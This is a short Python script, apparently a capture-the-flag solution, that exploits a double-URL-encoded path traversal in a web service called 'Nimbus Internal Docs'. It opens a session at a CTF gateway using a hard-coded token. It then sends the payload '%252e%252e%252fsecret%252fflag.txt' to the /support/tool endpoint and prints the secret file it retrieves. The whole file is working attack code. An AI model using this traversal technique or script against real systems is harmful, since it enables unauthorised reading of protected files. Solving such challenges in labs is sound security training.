import argparse
import html
import re
from urllib.parse import parse_qsl, urlparse

import requests


DEFAULT_GATEWAY = (
    "gateway.sanchoi.iahn.hanoi.vn:30038"
    "?fctftoken=eyJleHAiOjE3NzU4Nzg5NTMsInJvdXRlIjoidGVhbS0xMC0yMC1uaW1idXMtaW50ZXJuYWwt"
    "ZG9jcy0xNzc1ODc3MTQ0In0.grMR6bo4ehp555WIAbg_9amH0rUfSm9_S-W7-Cb1khg"
)
PAYLOAD = "%252e%252e%252fsecret%252fflag.txt"


def parse_gateway(gateway):
    parsed = urlparse("http://" + gateway)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    if "fctftoken" not in query:
        raise SystemExit("Gateway is missing fctftoken")
    return base_url, query["fctftoken"]


def bootstrap_session(session, base_url, token):
    response = session.get(
        f"{base_url}/",
        params={"fctftoken": token},
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code != 302:
        raise SystemExit(
            f"Gateway bootstrap failed: HTTP {response.status_code}\n{response.text}"
        )


def extract_preview_text(page):
    status_match = re.search(r"Result status:\s*([0-9]+)", page)
    content_match = re.search(r'<pre class="content">(.*?)</pre>', page, re.S)
    if not status_match or not content_match:
        raise SystemExit("Could not parse support preview response")
    status_code = int(status_match.group(1))
    content = html.unescape(content_match.group(1))
    return status_code, content


def main():
    parser = argparse.ArgumentParser(
        description="Exploit Nimbus Internal Docs via double-decoded path traversal."
    )
    parser.add_argument(
        "--gateway",
        default=DEFAULT_GATEWAY,
        help="Gateway URL in the form host:port?fctftoken=...",
    )
    parser.add_argument(
        "--payload",
        default=PAYLOAD,
        help="Asset payload sent to /support/tool",
    )
    args = parser.parse_args()

    base_url, token = parse_gateway(args.gateway)

    session = requests.Session()
    session.trust_env = False

    bootstrap_session(session, base_url, token)

    response = session.get(
        f"{base_url}/support/tool",
        params={"asset": args.payload},
        timeout=10,
    )
    if not response.ok:
        raise SystemExit(f"Exploit request failed: HTTP {response.status_code}\n{response.text}")

    status_code, content = extract_preview_text(response.text)
    print(f"[+] Preview status: {status_code}")
    print(content.strip())


if __name__ == "__main__":
    main()
